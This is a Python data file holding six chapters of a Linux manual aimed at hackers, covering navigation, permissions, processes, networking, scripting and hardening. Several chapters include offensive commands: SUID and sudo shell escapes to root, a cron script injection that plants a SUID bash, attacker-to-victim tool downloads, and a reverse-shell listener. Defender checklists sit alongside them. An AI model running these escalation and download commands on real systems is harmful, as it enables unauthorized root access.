"""The Linux Field Manual — a chaptered Linux-for-hackers manual.
Category: "Linux". Markdown-ish rendering (**bold**, `inline`, ```fences```).
"""

LINUX_MANUAL = [
    {
        "slug": "lxm-01-filesystem-navigation",
        "category": "Linux",
        "title": "Linux Manual Ch.1 — Filesystem & Navigation",
        "summary": "The Linux directory tree, moving around, and finding anything fast.",
        "body": """**The Filesystem Hierarchy Standard (FHS)**
Everything in Linux is a file under a single root `/`.
- `/bin`, `/usr/bin` — user commands
- `/sbin` — system/admin binaries
- `/etc` — configuration files (the loot zone)
- `/home` — user home dirs; `/root` — root's home
- `/var/log` — logs; `/var/www` — web roots
- `/tmp`, `/dev/shm` — world-writable (great for dropping tools)
- `/proc`, `/sys` — live kernel/process info (virtual)

**Navigation essentials**
```
pwd                 # where am I
ls -lah             # long, all, human sizes
cd -                # jump to previous dir
tree -L 2           # visual tree, 2 levels
```

**Finding things (a hacker's bread and butter)**
```
find / -name "*.conf" 2>/dev/null
find / -type f -mmin -10 2>/dev/null       # changed in last 10 min
find / -perm -4000 -type f 2>/dev/null     # SUID hunt
locate wordlists                           # fast, uses a db (updatedb)
which nmap; whereis nmap                    # where a binary lives
```

**Reading & searching file contents**
```
cat file; less file; head -n20 file; tail -f /var/log/syslog
grep -RIn -e password -e secret /etc 2>/dev/null   # recursive, line numbers
grep -E "([0-9]{1,3}\\.){3}[0-9]{1,3}" file         # extract IPs
```

**Links, wildcards & globbing**
```
ln -s /path/target linkname     # symlink
ls *.txt                        # glob all .txt
ls file{1,2,3}.txt              # brace expansion
```

**Quick wins**
- `/tmp` and `/dev/shm` survive most restrictions — stage payloads there.
- `history` and `~/.bash_history` leak commands & sometimes passwords.
- Config files in `/etc` and app dirs are where credentials hide.""",
    },
    {
        "slug": "lxm-02-users-permissions",
        "category": "Linux",
        "title": "Linux Manual Ch.2 — Users, Permissions & SUID",
        "summary": "Permission bits, ownership, sudo, and the SUID/capabilities tricks behind most privesc.",
        "body": """**Users & groups**
```
id; whoami; groups
cat /etc/passwd          # accounts (UID 0 = root)
cat /etc/group
sudo cat /etc/shadow     # password hashes (need root)
```

**Permission bits (rwx)**
Three triads: owner / group / other.
```
-rwxr-xr--  = owner rwx, group r-x, other r--
chmod 750 script.sh      # rwx r-x ---
chmod +x tool            # add execute
chown user:group file    # change ownership
umask                    # default permission mask
```
Numeric: r=4, w=2, x=1. `755 = rwxr-xr-x`, `644 = rw-r--r--`.

**Special bits — the privesc goldmine**
- **SUID (4xxx):** file runs with the **owner's** privileges. A root-owned SUID you can abuse = instant root.
```
find / -perm -4000 -type f 2>/dev/null
# then check GTFOBins for the binary, e.g.:
/usr/bin/find . -exec /bin/sh -p \\; -quit
```
- **SGID (2xxx):** runs with the group's privileges.
- **Sticky bit (1xxx):** on `/tmp`, only the owner can delete their files.

**Linux capabilities (finer-grained than SUID)**
```
getcap -r / 2>/dev/null
# cap_setuid on python = root:
./python -c 'import os; os.setuid(0); os.system("/bin/sh")'
```

**sudo — the #1 privesc check**
```
sudo -l                  # what can I run as root?
# any entry -> check GTFOBins for a shell escape, e.g.:
sudo vim -c ':!/bin/sh'
sudo less /etc/profile    # then :!sh
```

**Hardening notes (for defenders/reports)**
- Audit SUID/SGID binaries; remove unneeded ones.
- Give least-privilege sudo rules; never `ALL=(ALL) NOPASSWD: ALL` for normal users.
- Monitor `/etc/sudoers` and capabilities changes.""",
    },
    {
        "slug": "lxm-03-processes-systemd",
        "category": "Linux",
        "title": "Linux Manual Ch.3 — Processes, Services & systemd",
        "summary": "Inspecting processes, jobs, cron, and systemd units — including cron-based privesc.",
        "body": """**Processes**
```
ps aux --forest          # tree of all processes
ps -ef | grep ssh
top / htop               # live view
pgrep -a nginx           # find by name
kill -9 <pid>            # force kill
nice/renice              # priority
```

**Background jobs & persistence of your shell**
```
command &                # run in background
jobs; fg %1; bg %1
nohup ./long.sh &        # survive logout
disown -h %1
```

**Watching processes without root (privesc recon)**
`pspy` reveals cron jobs and commands run by other users/root:
```
./pspy64                 # watch for root-run scripts you can modify
```

**Cron — scheduled tasks (classic privesc)**
```
crontab -l               # current user's jobs
cat /etc/crontab; ls -la /etc/cron.*
# If root runs a script you can write to -> you get root:
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /path/writable/root-script.sh
```

**systemd services**
```
systemctl status ssh
systemctl list-units --type=service --state=running
systemctl enable --now myservice
journalctl -u ssh -f             # live logs for a unit
systemctl cat ssh                 # show the unit file
```
Writable service unit files or their `ExecStart` targets = privesc.

**Signals & resource info**
```
kill -l                  # list signals
free -h; df -h; du -sh *  # memory, disk
lsof -i                   # open network files/sockets
```

**Defender notes**
- Review cron and systemd timers for writable paths.
- Alert on new SUID files created by cron.
- Keep service `ExecStart` binaries root-owned and non-writable.""",
    },
    {
        "slug": "lxm-04-networking-cli",
        "category": "Linux",
        "title": "Linux Manual Ch.4 — Networking from the CLI",
        "summary": "Interfaces, connectivity, listeners, transfers and DNS — all from the terminal.",
        "body": """**Interfaces & addresses**
```
ip a                     # addresses (modern)
ip r                     # routing table
ip neigh                 # ARP cache (neighbors)
iwconfig                 # wireless
```

**Connectivity & discovery**
```
ping -c3 10.0.0.1
traceroute 10.0.0.1
nmap -sn 10.0.0.0/24     # who's up
ss -tulnp                # listening sockets + PIDs (replaces netstat)
```

**Netcat — the TCP/IP swiss army knife**
```
nc -lvnp 4444            # listen (reverse-shell catcher)
nc 10.0.0.5 80           # connect / banner grab
nc -zv 10.0.0.5 20-25    # port scan a small range
```

**File transfer between boxes**
```
# HTTP server (attacker)
python3 -m http.server 8000
# download (victim)
wget http://10.0.0.5:8000/linpeas.sh
curl -O http://10.0.0.5:8000/tool
# via nc
nc -lvnp 4444 > file     # receiver
nc 10.0.0.5 4444 < file  # sender
# scp over ssh
scp file user@10.0.0.5:/tmp/
```

**DNS from the CLI**
```
dig target.com any
dig +short mx target.com
host target.com
nslookup target.com
```

**Quick HTTP with curl**
```
curl -s -I https://target.com                  # headers only
curl -s -X POST -d 'u=admin&p=admin' URL        # post form
curl -s -H "Authorization: Bearer TOKEN" URL     # auth header
curl -sk https://target.com                     # ignore TLS errors
```

**SSH power moves (tunneling preview)**
```
ssh -L 8080:127.0.0.1:80 user@jump    # local forward
ssh -D 1080 user@jump                 # dynamic SOCKS proxy
ssh -R 4444:localhost:4444 user@box   # remote forward
```""",
    },
    {
        "slug": "lxm-05-bash-scripting",
        "category": "Linux",
        "title": "Linux Manual Ch.5 — Bash Scripting for Hackers",
        "summary": "Automate recon and exploitation with loops, conditionals, and one-liners.",
        "body": """**Script skeleton**
```
#!/usr/bin/env bash
set -euo pipefail        # fail fast, safer scripts
target="$1"
echo "[*] scanning $target"
```
Run: `chmod +x scan.sh && ./scan.sh 10.0.0.5`.

**Variables & command substitution**
```
host="10.0.0.5"
open=$(nmap -p- --min-rate 2000 "$host" | grep open)
echo "$open"
```

**Loops (the automation core)**
```
for ip in 10.0.0.{1..254}; do ping -c1 -W1 "$ip" &>/dev/null && echo "$ip up"; done
for port in 21 22 80 443; do nc -zv "$host" "$port" 2>&1; done
while read -r sub; do echo "testing $sub"; done < subs.txt
```

**Conditionals & tests**
```
if nc -zv "$host" 22 2>/dev/null; then echo "ssh open"; fi
[[ -f loot.txt ]] && echo "exists"
code=$(curl -s -o /dev/null -w '%{http_code}' "$url")
[[ "$code" == "200" ]] && echo "live: $url"
```

**Functions**
```
banner(){ echo "=== $1 ==="; }
banner "Recon"
```

**Useful hacker one-liners**
```
# ping sweep
for i in $(seq 1 254); do (ping -c1 -W1 10.0.0.$i &>/dev/null && echo 10.0.0.$i) & done; wait
# quick port scan
for p in $(seq 1 1000); do (echo >/dev/tcp/10.0.0.5/$p) 2>/dev/null && echo "$p open"; done
# extract all URLs from a file
grep -Eo 'https?://[^ "]+' page.html | sort -u
# base64 decode a blob
echo "$b64" | base64 -d
```

**Text processing combo (grep/awk/sed/cut)**
```
cat access.log | awk '{print $1}' | sort | uniq -c | sort -rn | head   # top IPs
cut -d: -f1 /etc/passwd                                                  # usernames
sed -n '10,20p' file                                                     # lines 10-20
```

**Scheduling your own recon**
```
# cron entry to run recon nightly
0 2 * * * /home/kali/recon.sh target.com >> /home/kali/recon.log 2>&1
```""",
    },
    {
        "slug": "lxm-06-packages-logs-hardening",
        "category": "Linux",
        "title": "Linux Manual Ch.6 — Packages, Logs & Hardening",
        "summary": "Package managers, log locations, and practical server hardening for blue-team value.",
        "body": """**Package management**
```
# Debian/Ubuntu/Kali
sudo apt update && sudo apt install nmap
apt list --installed; dpkg -l | grep ssh
# RHEL/Fedora
sudo dnf install nmap
# Arch
sudo pacman -S nmap
# language package managers
pip install requests; pipx install tool
```

**Logs — where the evidence lives**
```
/var/log/auth.log        # logins, sudo (Debian)
/var/log/secure          # RHEL equivalent
/var/log/syslog          # general
/var/log/apache2/*.log   # web
journalctl -xe           # systemd journal
last; lastb               # login history / failed logins
```
Attackers read logs for intel; defenders ship them to a SIEM and alert.

**Covering/clearing (attacker) vs protecting (defender)**
- Attacker (lab/RoE only): avoid noisy actions; know that clearing logs is itself detectable.
- Defender: make logs append-only, forward off-host, and monitor for gaps.

**Practical server hardening checklist**
```
# SSH
PermitRootLogin no          # /etc/ssh/sshd_config
PasswordAuthentication no   # keys only
AllowUsers deploy
# Firewall (ufw)
sudo ufw default deny incoming
sudo ufw allow 22/tcp
sudo ufw enable
# Automatic updates
sudo apt install unattended-upgrades
# fail2ban for brute-force
sudo apt install fail2ban && sudo systemctl enable --now fail2ban
```

**Users & auth hardening**
- Enforce strong passwords + MFA; lock unused accounts (`usermod -L`).
- Least-privilege sudo; audit with `sudo -l` as each user.
- Remove unneeded SUID binaries and packages (reduce attack surface).

**Integrity & monitoring**
```
sudo apt install aide && sudo aideinit     # file integrity baseline
auditd                                      # syscall auditing
```

**Reporting angle**
Map each weakness (root SSH login, no firewall, outdated packages, world-writable cron) to a concrete fix and CVSS, exactly as in the Ethical Hacking Manual Ch.12.""",
    },
]
